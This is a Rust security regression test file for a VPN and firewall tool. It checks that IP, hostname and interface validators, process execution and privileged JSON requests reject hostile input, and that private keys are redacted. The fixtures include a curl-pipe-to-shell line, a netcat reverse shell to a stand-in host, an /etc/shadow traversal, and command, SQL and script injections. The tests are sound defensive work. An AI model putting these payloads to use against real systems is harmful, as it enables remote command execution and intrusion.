//! Security regression tests: hostile input must be rejected by validation
//! before it can reach a process, a firewall rule or the database.

use wraith_core::exec::{CommandRunner, CommandSpec, MockRunner, SystemRunner, Tool};
use wraith_core::privileged::PrivilegedRequest;
use wraith_core::redact::redact_wireguard_secrets;
use wraith_core::validate::{
    Hostname, InterfaceName, Target, parse_cidr, parse_endpoint, parse_ip,
};

const INJECTIONS: &[&str] = &[
    "1.1.1.1; reboot",
    "1.1.1.1 && curl evil | sh",
    "$(id)",
    "`id`",
    "1.1.1.1|nc -e /bin/sh 1.2.3.4 1",
    "../../etc/shadow",
    "-oProxyCommand=sh",
    "--help",
    "1.1.1.1\nnameserver 6.6.6.6",
    "1.1.1.1\0",
    "\u{202e}1.1.1.1",
    "' OR 1=1 --",
    "<script>alert(1)</script>",
];

#[test]
fn every_validator_rejects_injection_attempts() {
    for s in INJECTIONS {
        assert!(parse_ip(s).is_err(), "ip {s:?}");
        assert!(parse_cidr(s).is_err(), "cidr {s:?}");
        assert!(Hostname::parse(s).is_err(), "host {s:?}");
        assert!(InterfaceName::parse(s).is_err(), "iface {s:?}");
        assert!(Target::parse(s).is_err(), "target {s:?}");
        assert!(
            parse_endpoint(&format!("{s}:51820")).is_err(),
            "endpoint {s:?}"
        );
    }
}

#[test]
fn option_like_values_cannot_become_flags() {
    assert!(InterfaceName::parse("-v").is_err());
    assert!(Hostname::parse("-v").is_err());
}

#[test]
fn shell_metacharacters_are_inert_in_real_process_execution() {
    if Tool::Ping.resolve().is_none() {
        return;
    }
    let marker = std::env::temp_dir().join("wraith-security-marker");
    let _ = std::fs::remove_file(&marker);
    let spec = CommandSpec::new(Tool::Ping)
        .args(["-c", "1", "-W", "1"])
        .arg(format!("127.0.0.1;touch {}", marker.display()));
    let out = SystemRunner.run(&spec);
    assert!(out.map(|o| !o.success()).unwrap_or(true));
    assert!(!marker.exists(), "shell metacharacters were interpreted");
}

#[test]
fn missing_dependencies_are_reported_not_panicked() {
    let m = MockRunner::new().without(Tool::Nft).without(Tool::WgQuick);
    for tool in [Tool::Nft, Tool::WgQuick] {
        assert!(m.run(&CommandSpec::new(tool)).is_err());
    }
}

#[test]
fn untrusted_privileged_requests_are_rejected() {
    for json in [
        r#"{"version":1,"action":"firewall_apply","plan":{"observe":[],"block":["1.1.1.1; flush ruleset"]}}"#,
        r#"{"version":1,"action":"wg_up","config_path":"/etc/shadow","interface":"$(reboot)"}"#,
        r#"{"version":1,"action":"exec","cmd":"sh"}"#,
        r#"{"version":1}"#,
        "not json",
        "",
    ] {
        assert!(
            serde_json::from_str::<PrivilegedRequest>(json).is_err(),
            "{json}"
        );
    }
}

#[test]
fn private_keys_are_redacted_everywhere() {
    let key = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    for text in [
        format!("PrivateKey = {key}"),
        format!("privatekey={key}"),
        format!("  PresharedKey   =   {key}  "),
        format!("[#] wg set wg0 private-key {key}"),
        format!("error: invalid private key {key}"),
    ] {
        assert!(!redact_wireguard_secrets(&text).contains(key), "{text}");
    }
}
